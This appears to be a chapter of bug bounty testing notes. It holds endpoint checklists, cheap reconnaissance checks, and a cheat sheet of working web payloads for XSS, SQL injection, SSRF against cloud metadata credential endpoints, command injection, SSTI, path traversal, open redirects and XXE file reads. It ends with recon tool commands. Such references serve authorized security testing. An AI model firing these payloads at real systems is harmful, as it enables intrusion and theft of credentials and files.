## Checklists

The short version of everything. Open these during a hunt, not the long sections.

### Per-endpoint checklist

Two minutes per interesting request, before you move on.

**The basics**

- [ ] Does it need auth? Try without the cookie
- [ ] Does it need a role? Try the low-privilege account
- [ ] Does it check ownership? Swap the id with B's object
- [ ] Does it check the parent? Change the org, tenant or team id
- [ ] Does the method matter? Try `PUT`, `PATCH`, `DELETE`, `OPTIONS`

**The inputs**

- [ ] Every parameter reflected? Check the context, then XSS
- [ ] Every parameter in a query? A quote, then a boolean pair
- [ ] Any URL or host parameter? SSRF with a callback
- [ ] Any file path or name? Traversal
- [ ] Any template rendered to a document? SSTI probe
- [ ] JSON body? Add `role`, `is_admin`, `tenant_id`, `verified`

**The response**

- [ ] Status differences with different inputs
- [ ] Errors that leak paths, versions or queries
- [ ] Content length differences with the same status
- [ ] Changing headers: `Location`, `Set-Cookie`, `Access-Control-Allow-Origin`
- [ ] Timing differences (three runs minimum)

**The context**

- [ ] In JS but not in the UI?
- [ ] An older API version?
- [ ] Does the mobile app call it differently?
- [ ] Is it cacheable? What is in the cache key?

**Before moving on**

- [ ] One line in the note: what you tried, what happened
- [ ] Raw request saved if something changed
- [ ] Added to open leads with the next step

### Quick wins

Thirty minutes of cheap checks for when a session is going nowhere.

1. **`/admin`, `/api`, `/graphql`, `/actuator`, `/swagger.json`, `/.git/config`, `/.env`** on the main app. Five minutes.
2. **Password reset flow.** Request one for your own account, read the link, try a host header, try the token twice, try it with a different email. Ten minutes.
3. **Registration with an extra field:** `{"email":"x","password":"y","role":"admin","is_admin":true}`, then check your own profile.
4. **Two-account id swap** on the most valuable object: invoice, order, file, message.
5. **`OPTIONS` and `TRACE`** on the main API path.
6. **Old API version:** `/api/v1` where the app uses `/v2`.
7. **CORS:** `Origin: https://evil.com` on an authenticated endpoint.
8. **Error harvest:** a bad type, bad JSON, a huge number, then read the responses.
9. **Takeover scan** on the host list you already have: `nuclei -l hosts.txt -tags takeover`.
10. **JS grep** for `api`, `internal`, `admin`, `token`, `key` in bundles you already downloaded.

**Hit looks like** A hit means stop the checklist and follow it until it is proven or dead. Nothing hitting is normal and it is information: the easy layer is gone, so go back to the inventory or write the session up.

### Payload cheatsheet

The syntax you always forget. Context first, payload second.

**XSS**

```
HTML body        <img src=x onerror=alert(1)>
HTML body        <svg onload=alert(1)>
attribute        " onmouseover="alert(1)
attribute        '><script>alert(1)</script>
inside script    </script><script>alert(1)</script>
inside script    '-alert(1)-'
href/src         javascript:alert(1)
no parens        <img src=x onerror=alert`1`>
blind            <script src=//my.collab/x.js></script>
```

**SQL injection**

```
error            '
boolean          ' AND 1=1-- -     /  ' AND 1=2-- -
time (mysql)     ' AND SLEEP(5)-- -
time (postgres)  ';SELECT pg_sleep(5)-- -
time (mssql)     ';WAITFOR DELAY '0:0:5'-- -
union            ' UNION SELECT 1,version(),3-- -
order by         ' ORDER BY 1-- -
```

**SSRF**

```
local            http://127.0.0.1:80/
local bypass     http://127.1/  http://0.0.0.0/  http://2130706433/
ipv6             http://[::1]/  http://[::ffff:127.0.0.1]/
dns              http://127.0.0.1.nip.io/
userinfo         http://target.com@127.0.0.1/
aws metadata     http://169.254.169.254/latest/meta-data/iam/security-credentials/
gcp metadata     http://metadata.google.internal/computeMetadata/v1/  (+ Metadata-Flavor: Google)
azure metadata   http://169.254.169.254/metadata/instance?api-version=2021-02-01  (+ Metadata: true)
```

**Command injection**

```
; id
| id
&& id
$(id)
`id`
%0a id
; sleep 5
| nslookup my.collab
```

**SSTI**

```
{{7*7}}          Jinja2, Twig
{{7*'7'}}        7777777 = Twig, 49 = Jinja2
${7*7}           Freemarker, JSP EL
<%= 7*7 %>       ERB, EJS
#{7*7}           Ruby
{7*7}            Smarty
{{config}}       Jinja2, if it renders you have object access
```

**Path traversal**

```
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd
/etc/passwd
C:\Windows\win.ini
```

**Open redirect**

```
//evil.com
https://target.com@evil.com
https://target.com.evil.com
\/\/evil.com
%2f%2fevil.com
/redirect?url=//evil.com
```

**XXE**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

**Hit looks like** These are shapes, not a script. Change them per target and check the context before firing, because a payload that does not fit the parser is noise in the logs.

### Tool commands

The flags you forget most. The rest of the commands sit in the recon section where you use them.

```bash
subfinder -d example.com -all -silent            # passive subs
cat subs.txt | alterx -silent | dnsx -a -resp    # permutations
httpx -l resolved.txt -title -tech-detect -sc    # probe
ffuf -u https://x/FUZZ -w list.txt -fs 1234 -t 40  # content, catch-all filtered
katana -u https://x -jc -d 4 -silent             # crawl + JS
gau example.com | sort -u                        # archive URLs
naabu -host x -top-ports 1000 -silent            # ports
interactsh-client -v                             # callbacks
```

**Hit looks like** Keep concurrency low and halve every default on a live target. Log everything to a dated file so the report can quote the command, and read a template before running it because some send writes.

